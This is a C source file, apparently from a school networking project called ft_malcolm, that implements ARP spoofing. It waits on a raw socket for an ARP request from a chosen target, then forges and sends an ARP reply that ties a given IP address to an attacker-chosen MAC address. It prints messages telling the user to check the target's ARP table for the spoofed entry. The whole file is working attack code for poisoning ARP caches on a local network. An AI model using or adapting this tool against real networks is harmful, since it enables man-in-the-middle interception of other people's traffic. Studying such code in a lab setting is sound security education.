#include "ft_malcolm.h"

static int is_matching_request(struct arp_packet *frame, t_ctx *data) {
    if (!data) return -1;

    if (ntohs(frame->oper) != 1)
        return 0;
    if (ft_memcmp(frame->spa, data->tgt_ip, 4) != 0)
        return 0;
    if (ft_memcmp(frame->sha, data->tgt_mac, 6) != 0)
        return 0;
    if (ft_memcmp(frame->tpa, data->src_ip, 4) != 0)
        return 0;
    return 1;
}

int wait_for_arp_request(int sock_fd, t_ctx *data) {
    uint8_t             buf[ETH_FRAME_LEN];
    ssize_t	            bytes;
    struct arp_packet   *frame;

    if (!data) return -1;

    while (!g_stop) {
        bytes = recvfrom(sock_fd, buf, ETH_FRAME_LEN, 0, NULL, NULL);
        if (bytes == -1) {
            if (errno == EINTR && g_stop) {
		        error_message(errno, "was forcibly terminated!", NULL);
                return -1;
            }
            
		    error_message(errno, NULL, NULL);
		    return (-1);
	    }

        if((size_t)bytes < (sizeof(struct eth_header) + sizeof(struct arp_packet))) 
            continue;

        frame = (struct arp_packet*)(buf + sizeof(struct eth_header));

        if (is_matching_request(frame, data)) {
            print_request_info(frame);
            debug_print_arp_frame((struct arp_frame*)buf, data->isVarbose);
            break;
        }
    }
    return 0;
}

static void build_arp_reply(struct arp_frame *reply, t_ctx *data) {
    if (!data) return;

    ft_bzero(reply, sizeof(struct arp_frame));
    
    //filling 14-bytes Enthernet Header
    ft_memcpy(reply->eth.dst_mac, data->tgt_mac, 6);
    ft_memcpy(reply->eth.src_mac, data->src_mac, 6);
    reply->eth.ethertype = htons(0x0806);
    
    //filling 28-bytes ARP payload
    reply->arp.htype = htons(1);
    reply->arp.ptype = htons(0x0800);
    reply->arp.hlen = 6;
    reply->arp.plen = 4;
    reply->arp.oper = htons(2);
    ft_memcpy(reply->arp.sha, data->src_mac, 6);
    ft_memcpy(reply->arp.spa, data->src_ip, 4);
    ft_memcpy(reply->arp.tha, data->tgt_mac, 6);
    ft_memcpy(reply->arp.tpa, data->tgt_ip, 4);
}

int send_arp_reply(int sock_fd, t_ctx *data) {
    struct arp_frame    reply;
    struct sockaddr_ll  sll;
    
    if (!data) return -1;

    build_arp_reply(&reply, data);
    ft_bzero(&sll, sizeof(struct sockaddr_ll));
    sll.sll_family = AF_PACKET;
    sll.sll_protocol = htons(ETH_P_IP);
    sll.sll_ifindex = data->ifindex;
    sll.sll_pkttype = PACKET_MULTICAST;
    sll.sll_halen = 6;
    ft_memcpy(sll.sll_addr, data->tgt_mac, 6);

    // send enthernet frame
    printf("Now sending an ARP reply to the target address with spoofed source, please wait...\n");
    if (sendto(sock_fd, &reply, sizeof(struct arp_frame), 0, 
            (struct sockaddr *)&sll, sizeof(struct sockaddr_ll)) == -1)
    {
        error_message(errno, NULL, NULL);
		return (-1);
    }
    printf("Sent an ARP reply packet, you may now check the arp table on the target.\n");
    debug_print_arp_frame(&reply, data->isVarbose);

    return 0;
}